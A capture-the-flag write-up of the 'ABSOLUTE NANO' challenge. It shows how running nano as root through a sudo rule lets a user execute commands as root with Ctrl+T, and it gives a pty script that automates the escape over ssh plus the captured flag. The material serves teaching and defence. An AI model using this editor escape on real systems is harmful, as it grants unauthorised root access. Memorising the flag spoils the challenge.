# ABSOLUTE NANO

## Overview

This is a **Medium General Skills** challenge from **picoCTF 2026**, made by *Darkraicg492*.

The description says: "You have complete power with nano. Think you can get the flag?"

`nano` is a small terminal text editor. Like most editors, it can read files and run helper commands. If you can run `nano` as root, you can usually read anything.

## Goal

Use `nano` to read or change a file that belongs to root.

## Tools Used

| Tool | What it does |
| --- | --- |
| `ssh` | Connects to the challenge machine. |
| `sudo -l` | Shows allowed commands. |
| `nano` | Editor with `Ctrl+T` (execute) and `Ctrl+R` (read file). |
| `python` + `pty` | Drives an interactive program from a script. |

## Important Concepts

- **Editor escape:** editors can open files and run commands, so `sudo nano` is almost `sudo shell`.
- **`Ctrl+T`:** in nano, runs a shell command.
- **`Ctrl+R`:** in nano, inserts another file into the buffer.
- **Interactive program:** nano needs a real terminal (a pty).

## Step-by-Step Explanation

![The ABSOLUTE NANO challenge page](images/challenge-overview.png)

### Step 1: Log in and check sudo

```bash
ssh -p <port> ctf-player@<host>
sudo -l
```

```text
User ctf-player may run the following commands on challenge:
    (ALL) NOPASSWD: /bin/nano /etc/sudoers
```

You may edit `/etc/sudoers` with nano, as root.

### Step 2: Look at the flag

```bash
ls -la
cat flag.txt
```

```text
-r--r----- 1 root root 35 ... flag.txt
cat: flag.txt: Permission denied
```

### Step 3: Open nano as root

```bash
sudo -n /bin/nano /etc/sudoers
```

### Step 4: Use nano's Execute function

Press `Ctrl+T`. At the prompt, type:

```text
chmod 644 /home/ctf-player/flag.txt
```

Press Enter, then `Ctrl+X` to exit (answer `n` if nano asks to save).

### Step 5: Read the flag

```bash
cat flag.txt
```

```text
academy{n4n0_411_7h3_w4y_3dd3b191}
```

### Automating it

`nano` draws a full screen, so a normal pipe is not enough. Use a pty:

```python
import os, pty, subprocess, time
master, slave = pty.openpty()
proc = subprocess.Popen(["ssh", "-tt", "-p", "<port>", "ctf-player@<host>",
                         "sudo -n /bin/nano /etc/sudoers"],
                        stdin=slave, stdout=slave, stderr=slave)
os.close(slave)
time.sleep(6)
os.write(master, b"\\x14")                                   # Ctrl+T
time.sleep(1)
os.write(master, b"chmod 644 /home/ctf-player/flag.txt\\r")  # command
time.sleep(2)
os.write(master, b"\\x18")                                   # Ctrl+X
time.sleep(1)
os.write(master, b"n")                                       # do not save
```

## Result

```text
academy{n4n0_411_7h3_w4y_3dd3b191}
```

## What We Learned

- Allowing any editor through sudo gives root access in practice.
- Interactive programs need a pty, not a simple pipe.
- Defenders should use `sudoedit` with a fixed file list, never `sudo nano`.
